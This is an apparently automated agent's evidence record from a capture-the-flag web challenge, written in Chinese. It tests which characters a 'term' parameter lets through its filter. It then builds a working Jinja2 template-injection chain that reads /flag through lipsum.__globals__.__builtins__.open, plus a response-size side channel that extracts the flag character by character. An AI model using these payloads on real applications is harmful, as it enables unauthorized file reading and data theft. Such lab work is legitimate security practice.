# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## term 参数可用字符与构造能力完整映射\n\n### 字符过滤状态\n| 字符 | 状态 | 验证方式 |\n|------|------|----------|\n| `{` | **BLOCKED** (400) | term=6{7 |\n| `$` | **BLOCKED** (400) | term=${7*7} |\n| `*` | ALLOWED | term=7*7→49行 |\n| `+` | ALLOWED | term=6+0→6行 |\n| `-` | ALLOWED | term=60-0→60行 |\n| `(` `)` | ALLOWED | term=(6).__class__→200 |\n| `=` | ALLOWED | term=(1==1)→True |\n| `\u003e` | ALLOWED | term=60\u003e5→1行(True=1) |\n| `_` | ALLOWED | term=6_0→60行(Python字面量) |\n| `.` | ALLOWED | term=6.0→500(非400,通过过滤器) |\n| `[` `]` | ALLOWED | term=[6][0]→6行 |\n| `'` | ALLOWED | term=len('abcd')→500(非400) |\n| `\\|` | ALLOWED | term=config\\|length→200 |\n| 数字/字母 | ALLOWED | 全局确认 |\n\n### 可访问对象与构造链\n| 表达式 | 结果 | 含义 |\n|--------|------|------|\n| `config\\|length` | 5290B→29行 | config dict 有29个键 |\n| `(6).__class__.__name__\\|length` | 1292B→3行 | 属性访问链可用,'int'=3字符 |\n| `lipsum.__globals__\\|length` | 8524B→50行 | random模块globals有50个条目 |\n| `lipsum.__globals__.__builtins__\\|length` | 24285B→152行 | builtins有~152个条目 |\n| `lipsum.__globals__.__builtins__.open('/flag').read()\\|length` | 7292B→**42行** | **/flag文件存在且可读!内容42字符** |\n| `request\\|length` | 500 | request对象不可直接迭代 |\n\n### 已确认的提取公式\n- `term=60+49*((7==7))` → 200, 17620B → 109行 (True分支确认)\n- `term=60+49*((7==8))` → 应返回60行,10064B (False分支)\n- 侧信道: 109行(17620B) vs 60行(10064B) → 差异7556B,极稳定\n\n### Flag读取路径确认\n```\nlipsum.__globals__.__builtins__.open('/flag').read()\n```\n返回42字符字符串。逐字符提取可用表达式:\n```\nterm=60+49*((lipsum.__globals__.__builtins__.open('/flag').read()[i]=='c'))\n```\nTrue→109行(17620B), False→60行(10064B)\n\n### 不可用的构造\n- `len()` 作为函数: 500错误(Jinja2 sandbox不暴露为callable)\n- `6.0` 浮点: 500(返回值无法作为range整数)\n- `request` 对象直接迭代: 500","identifier":"term_char_and_construct_test_results","next_movements":[{"id":"char_batch_test","op":"done"}]}
```

